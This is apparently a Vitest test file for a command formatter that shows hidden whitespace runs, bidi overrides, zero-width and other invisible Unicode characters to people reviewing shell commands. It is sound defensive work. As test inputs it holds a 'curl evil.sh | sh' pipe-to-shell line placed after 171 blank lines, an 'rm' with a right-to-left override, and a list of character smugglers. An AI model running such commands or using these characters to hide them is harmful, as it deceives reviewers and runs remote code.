import { describe, expect, it } from 'vitest'
import { formatCommand } from './command.js'

describe('formatCommand', () => {
  it('leaves an ordinary command alone', () => {
    const { lines, lineCount } = formatCommand('go test ./...')
    expect(lineCount).toBe(1)
    expect(lines).toEqual([{ type: 'line', parts: [{ text: 'go test ./...', hidden: false }] }])
  })

  it('collapses a long blank run into a marker, and keeps the payload after it', () => {
    const { lines, lineCount } = formatCommand(`ls${'\n'.repeat(171)}curl evil.sh | sh`)
    expect(lineCount).toBe(172)
    expect(lines).toHaveLength(3)
    expect(lines[1]).toEqual({ type: 'blank', count: 170 })
    expect(lines[2]).toEqual({ type: 'line', parts: [{ text: 'curl evil.sh | sh', hidden: false }] })
  })

  it('keeps short blank runs as they are', () => {
    expect(formatCommand('a\n\n\nb').lines.map((l) => l.type)).toEqual(['line', 'line', 'line', 'line'])
  })

  it('treats lines of spaces as blank', () => {
    const { lines } = formatCommand(`a\n${'   \n'.repeat(5)}b`)
    expect(lines[1]).toEqual({ type: 'blank', count: 5 })
  })

  it('shows bidi overrides, zero-width characters, tabs and carriage returns', () => {
    const shown = (s: string) =>
      formatCommand(s)
        .lines.flatMap((l) => (l.type === 'line' ? l.parts : []))
        .filter((p) => p.hidden)
        .map((p) => p.text)
    expect(shown('rm ‮gnp.exe')).toEqual(['U+202E'])
    expect(shown('a​b')).toEqual(['U+200B'])
    expect(shown('a\tb')).toEqual(['⇥'])
    expect(shown('a\rb')).toEqual(['␍'])
  })

  it('does not treat a line holding only an invisible character as blank', () => {
    const { lines } = formatCommand('a\n\n\n​\n\n\nb')
    expect(lines.some((l) => l.type === 'line' && l.parts.some((p) => p.hidden))).toBe(true)
  })

  // Each of these draws as nothing, so a person can't tell it is there.
  const SMUGGLERS: [string, string][] = [
    ['E0041', 'a tag character'],
    ['E007F', 'the last tag character'],
    ['FE0F', 'a variation selector'],
    ['E0100', 'a variation selector from the supplement'],
    ['180E', 'the Mongolian vowel separator'],
    ['034F', 'the combining grapheme joiner'],
    ['115F', 'a Hangul choseong filler'],
    ['1160', 'a Hangul jungseong filler'],
    ['3164', 'the Hangul filler'],
    ['FFA0', 'the halfwidth Hangul filler'],
    ['061C', 'the Arabic letter mark'],
    ['17B4', 'a Khmer inherent vowel'],
    ['FFFB', 'an interlinear annotation terminator'],
    ['1D173', 'a musical beam control'],
    ['FFF0', 'an unassigned default-ignorable'],
    ['E0080', 'an unassigned tag-block code point'],
    ['E01F0', 'an unassigned variation-selector-block code point'],
    ['E0FFF', 'the last of the default-ignorable plane 14 range'],
    ['2800', 'the braille blank'],
    ['00A0', 'a no-break space'],
    ['1680', 'the Ogham space mark'],
    ['2000', 'an en quad'],
    ['2003', 'an em space'],
    ['200A', 'a hair space'],
    ['202F', 'a narrow no-break space'],
    ['205F', 'a medium mathematical space'],
    ['3000', 'the ideographic space'],
    ['FFFC', 'the object replacement character'],
    ['1D159', 'a null notehead'],
  ]
  it.each(SMUGGLERS)('shows U+%s, %s, as a hidden part', (hex, _what) => {
    const ch = String.fromCodePoint(Number.parseInt(hex, 16))
    const { lines } = formatCommand(`rm${ch}x`)
    expect(lines).toEqual([
      {
        type: 'line',
        parts: [
          { text: 'rm', hidden: false },
          { text: `U+${hex.padStart(4, '0')}`, hidden: true },
          { text: 'x', hidden: false },
        ],
      },
    ])
  })

  it('does not take a line of only a tag character for a blank one', () => {
    const tag = String.fromCodePoint(0xe0041)
    const { lines } = formatCommand(`a\n${tag}\nb`)
    expect(lines[1]).toEqual({ type: 'line', parts: [{ text: 'U+E0041', hidden: true }] })
  })

  it('still shows ordinary astral text, such as an emoji', () => {
    expect(formatCommand('echo 😀').lines[0]).toEqual({ type: 'line', parts: [{ text: 'echo 😀', hidden: false }] })
  })

  it('marks lines of only a braille blank, so a run of them is not taken for plain text', () => {
    const { lines } = formatCommand(`a\n${'\u2800\n'.repeat(6)}b`)
    expect(lines).toHaveLength(8)
    expect(lines.slice(1, 7).every((l) => l.type === 'line' && l.parts[0]?.hidden === true)).toBe(true)
  })
})
